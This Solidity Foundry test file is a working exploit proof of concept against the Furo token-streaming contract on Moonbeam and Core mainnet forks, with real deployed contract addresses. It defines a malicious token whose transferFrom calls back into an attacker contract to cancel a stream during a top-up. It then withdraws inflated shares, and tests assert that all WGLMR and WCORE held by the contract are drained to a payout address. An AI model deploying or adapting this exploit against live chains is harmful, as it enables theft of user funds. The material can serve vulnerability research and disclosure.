// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";

interface IFuroStream {
    function setBentoBoxApproval(address user, bool approved, uint8 v, bytes32 r, bytes32 s) external;
    function createStream(address recipient, address token, uint64 startTime, uint64 endTime, uint256 amount, bool fromBentoBox) external payable returns (uint256 streamId, uint256 depositedShares);
    function updateStream(uint256 streamId, uint128 topUpAmount, uint64 extendTime, bool fromBentoBox) external payable returns (uint256 depositedShares);
    function cancelStream(uint256 streamId, bool toBentoBox) external returns (uint256 senderBalance, uint256 recipientBalance);
    function withdrawFromStream(uint256 streamId, uint256 sharesToWithdraw, address withdrawTo, bool toBentoBox, bytes calldata taskData) external returns (uint256 recipientBalance, address to);
    function streams(uint256) external view returns (address sender, address token, uint128 depositedShares, uint128 withdrawnShares, uint64 startTime, uint64 endTime);
}
interface IBentoBox {
    function setMasterContractApproval(address user, address masterContract, bool approved, uint8 v, bytes32 r, bytes32 s) external;
    function balanceOf(address token, address user) external view returns (uint256);
    function wethToken() external view returns (address);
    function whitelistedMasterContracts(address) external view returns (bool);
}
contract MaliciousToken {
    address public hook;
    bool public armed;
    function setHook(address h, bool a) external { hook = h; armed = a; }
    function transferFrom(address, address, uint256) external returns (bool) {
        if (armed) {
            armed = false;
            (bool ok,) = hook.call(abi.encodeWithSignature("onDeposit()"));
            require(ok, "hook failed");
        }
        return true;
    }
    function transfer(address, uint256) external pure returns (bool) { return true; }
    function approve(address, uint256) external pure returns (bool) { return true; }
    function balanceOf(address) external pure returns (uint256) { return 0; }
    function totalSupply() external pure returns (uint256) { return 1_000_000_000_000_000_000_000_000; }
}
contract FuroExploit {
    IFuroStream public furo;
    IBentoBox public bento;
    MaliciousToken public token;
    uint256 public streamId;
    address public payout;
    constructor(IFuroStream f, IBentoBox b, MaliciousToken t, address p) {
        furo = f; bento = b; token = t; payout = p;
    }
    function onDeposit() external {
        require(msg.sender == address(token), "only token");
        furo.cancelStream(streamId, false);
    }
    function prepare(uint128 topUpShares) external {
        bento.setMasterContractApproval(address(this), address(furo), true, 0, bytes32(0), bytes32(0));
        token.setHook(address(this), false);
        (uint256 id,) = furo.createStream(address(this), address(token), uint64(block.timestamp), uint64(block.timestamp + 100), 1_000_000, false);
        streamId = id;
        token.setHook(address(this), true);
        furo.updateStream(streamId, topUpShares, 0, false);
    }
    function execute(uint256 shares) external {
        furo.withdrawFromStream(streamId, shares, payout, false, "");
    }
    receive() external payable {}
}
contract FuroForkTest is Test {
    address constant FURO = 0x4ab2FC6e258a0cA7175D05fF10C5cF798A672cAE;
    address constant BENTO = 0x80C7DD17B01855a6D2347444a0FCC36136a314de;
    address constant WGLMR = 0xAcc15dC74880C9944775448304B263D191c6077F;
    uint256 constant PIN = 16796699;

    function test_fork_moonbeam_drains_all_stream_wglmr() public {
        vm.createSelectFork("https://moonbeam.api.onfinality.io/public", PIN);
        uint256 shares = IBentoBox(BENTO).balanceOf(WGLMR, FURO);
        emit log_named_uint("FuroStream WGLMR shares at pin", shares);
        assertEq(shares, 1_000_000_000_000_000_000);
        assertTrue(IBentoBox(BENTO).whitelistedMasterContracts(FURO));
        MaliciousToken tok = new MaliciousToken();
        address payout = address(0xBEEF01);
        FuroExploit exp = new FuroExploit(IFuroStream(FURO), IBentoBox(BENTO), tok, payout);
        uint256 beforeBal = payout.balance;
        exp.prepare(uint128(shares));
        vm.warp(block.timestamp + 2);
        vm.roll(block.number + 1);
        exp.execute(shares);
        assertEq(IBentoBox(BENTO).balanceOf(WGLMR, FURO), 0, "FuroStream WGLMR shares not drained");
        assertEq(payout.balance - beforeBal, shares, "payout did not receive unwrapped GLMR");
    }

    function test_fork_core_drains_all_stream_wcore() public {
        address FURO_C = 0x33d91116e0370970444B0281AB117e161fEbFcdD;
        address BENTO_C = 0x1400feFD6F9b897970f00Df6237Ff2B8b27Dc82C;
        address WCORE = 0x40375C92d9FAf44d2f9db9Bd9ba41a3317a2404f;
        vm.createSelectFork("https://rpc.coredao.org", 41762225);
        uint256 shares = IBentoBox(BENTO_C).balanceOf(WCORE, FURO_C);
        emit log_named_uint("FuroStream WCORE shares at Core pin", shares);
        assertEq(shares, 2_000_000_000_000_000_000);
        assertTrue(IBentoBox(BENTO_C).whitelistedMasterContracts(FURO_C));
        MaliciousToken tok = new MaliciousToken();
        address payout = address(0xBEEF02);
        FuroExploit exp = new FuroExploit(IFuroStream(FURO_C), IBentoBox(BENTO_C), tok, payout);
        uint256 beforeBal = payout.balance;
        exp.prepare(uint128(shares));
        vm.warp(block.timestamp + 2);
        vm.roll(block.number + 1);
        exp.execute(shares);
        assertEq(IBentoBox(BENTO_C).balanceOf(WCORE, FURO_C), 0, "FuroStream WCORE shares not drained");
        assertEq(payout.balance - beforeBal, shares, "payout did not receive unwrapped CORE");
    }
}
